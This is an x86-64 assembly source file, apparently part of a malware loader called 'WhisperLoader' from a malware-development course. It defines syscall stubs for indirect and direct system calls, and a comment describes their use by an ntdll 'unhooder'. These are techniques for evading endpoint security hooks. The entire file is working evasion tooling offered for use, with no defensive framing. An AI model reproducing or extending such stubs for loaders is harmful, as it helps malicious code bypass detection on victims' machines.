# Copyright 2026 MalDev Academy (converted from MASM to GAS for mingw)
# WhisperLoader - Licensed under the Apache License, Version 2.0

    .data
    .globl wSystemCallNumber
    .align 4
wSystemCallNumber:
    .long 0

    .globl qSyscallInsAdress
    .align 8
qSyscallInsAdress:
    .quad 0

    .text
    .globl SetSSn
SetSSn:
    movl %ecx, wSystemCallNumber(%rip)
    movq %rdx, qSyscallInsAdress(%rip)
    ret

    .globl RunSyscall
RunSyscall:
    movq %rcx, %r10
    movl wSystemCallNumber(%rip), %eax
    jmp *qSyscallInsAdress(%rip)
    ret

# Local 'syscall; ret' in the loader's own executable code. Used by the
# ntdll unhooder while ntdll .text is RW (non-executable): the indirect
# RunSyscall stub would return into ntdll and fault (DEP).
    .globl RunSyscallLocal
RunSyscallLocal:
    movq %rcx, %r10
    movl wSystemCallNumber(%rip), %eax
    syscall
    ret
